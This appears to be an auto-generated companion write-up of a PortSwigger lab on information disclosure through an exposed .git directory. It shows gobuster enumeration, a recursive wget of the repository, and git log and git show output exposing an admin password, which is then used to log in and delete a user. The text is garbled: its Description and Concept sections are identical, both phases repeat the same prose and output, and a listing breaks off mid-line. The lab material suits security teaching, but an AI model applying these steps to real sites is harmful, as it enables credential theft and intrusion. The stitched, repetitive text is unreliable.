# Information disclosure in version control history

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8F3A2DA504ED687B`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Information-Disclosure/ID-5/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Information-Disclosure/ID-5/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Information disclosure in version control history! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Information disclosure in version control history! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Information disclosure in version control history and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

gobuster, dirb, wget, git

## Phases

### exploitation: Exploitation

Home page: Let's enumerate hidden directories via gobuster! In here, we found a /.git directory! Which is the a GitHub repository directory! Let's download all the files via wget! Now, we can use git to view all the commit logs! Remove admin password from config... Sounds interesting, let's print that commit: Found administrator password: <REDACTED_SECRET> Let's login as administrator and delete user carlos! We did it!

Documented artifact:
┌──(root🌸siunam)-[~/…/Information-Disclosure/ID-5/0a47009c044c09ccc04c188e005e0021.web-security-academy.net/.git]
└─# git log 
commit 06670302fd84e7c4e3133cb66af887286d107065 (HEAD -> master)
Author: Carlos Montoya 
Date:   Tue Jun 23 14:05:07 2020 +0000

    Remove admin password from config

commit 9001d061c821c7ec692f8b0a3d53656815f295d0
Author: Carlos Montoya 
Date:   Mon Jun 22 16:23:42 2020 +0000

    Add skeleton admin panel

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Information-Disclosure/ID-5]
└─# gobuster dir -u https://0a47009c044c09ccc04c188e005e0021.web-security-academy.net/ -w /usr/share/wordlists/dirb/common.txt -t 40 
[...]
/.git/HEAD            (Status: 200) [Size: 23]
[...]
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Information-Disclosure/ID-5]
└─# wget -r https://0a47009c044c09ccc04c188e005e0021.web-security-academy.net/.git

┌──(root🌸siunam)-[~/…/Information-Disclosure/ID-5]
└─# cd 0a47009c044c09ccc04c188e005e0021.web-security-academy.net/.git;ls -lah               
total 52K
drwxr-xr-x  7 root root 4.0K Dec 16 06:25 .
drwxr-xr-x  3 root root 4.0K Dec 16 06:24 ..
-rw-r--r--  1 root root   34 Dec 16 06:24 COMMIT_EDITMSG
-rw-r--r--  1 root root  152 Dec 16 06:24 config
-rw-r--r--  1 root root   73 Dec 16 06:24 description
-rw-r--r--  1 root root   23 Dec 16 06:24 HEAD
drwxr-xr-x  2 root root 4.0K Dec 16 06:25 hooks
-rw-r--r--  1 root root  225 Dec 16 06:24 index
-rw-r--r--  1 root root 1.2K Dec 16 06:25 index.html
drwxr-xr-x  2 root root 4.0K Dec 16 06:25 info
drwxr-xr-x  3 root root 4.0K Dec 16 06:25 logs
drwxr-xr-x 10 root root 4.0K Dec 16 06:25 objects
drwxr-xr-x  4 root root 4.0K Dec 16

### exploitation: Exploitation (command 2)

Home page: Let's enumerate hidden directories via gobuster! In here, we found a /.git directory! Which is the a GitHub repository directory! Let's download all the files via wget! Now, we can use git to view all the commit logs! Remove admin password from config... Sounds interesting, let's print that commit: Found administrator password: <REDACTED_SECRET> Let's login as administrator and delete user carlos! We did it!

Documented artifact:
┌──(root🌸siunam)-[~/…/Information-Disclosure/ID-5/0a47009c044c09ccc04c188e005e0021.web-security-academy.net/.git]
└─# git show 06670302fd84e7c4e3133cb66af887286d107065
commit 06670302fd84e7c4e3133cb66af887286d107065 (HEAD -> master)
Author: Carlos Montoya 
Date:   Tue Jun 23 14:05:07 2020 +0000

    Remove admin password from config

diff --git a/admin.conf b/admin.conf
index 2972fb2..21d23f1 100644
--- a/admin.conf
+++ b/admin.conf
@@ -1 +1 @@
-ADMIN_PASSWORD=05psjctjzftuafv8menz
+ADMIN_PASSWORD=env('ADMIN_PASSWORD')

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Information-Disclosure/ID-5]
└─# gobuster dir -u https://0a47009c044c09ccc04c188e005e0021.web-security-academy.net/ -w /usr/share/wordlists/dirb/common.txt -t 40 
[...]
/.git/HEAD            (Status: 200) [Size: 23]
[...]
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Information-Disclosure/ID-5]
└─# wget -r https://0a47009c044c09ccc04c188e005e0021.web-security-academy.net/.git

┌──(root🌸siunam)-[~/…/Information-Disclosure/ID-5]
└─# cd 0a47009c044c09ccc04c188e005e0021.web-security-academy.net/.git;ls -lah               
total 52K
drwxr-xr-x  7 root root 4.0K Dec 16 06:25 .
drwxr-xr-x  3 root root 4.0K Dec 16 06:24 ..
-rw-r--r--  1 root root   34 Dec 16 06:24 COMMIT_EDITMSG
-rw-r--r--  1 root root  152 Dec 16 06:24 config
-rw-r--r--  1 root root   73 Dec 16 06:24 description
-rw-r--r--  1 root root   23 Dec 16 06:24 HEAD
drwxr-xr-x  2 root root 4.0K Dec 16 06:25 hooks
-rw-r--r--  1 root root  225 Dec 16 06:24 index
-rw-r--r--  1 root root 1.2K Dec 16 06:25 index.html
drwxr-xr-x  2 root root 4.0K Dec 16 06:25 info
drwxr-xr-x  3 root root 4.0K Dec 16 06:25 logs
drwxr-xr-x 10 root root 4.0K Dec 16 06:25 objects
drwxr-xr-x  4 root root 4.0K Dec 16

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Information-Disclosure/ID-5/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Information-Disclosure/ID-5/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
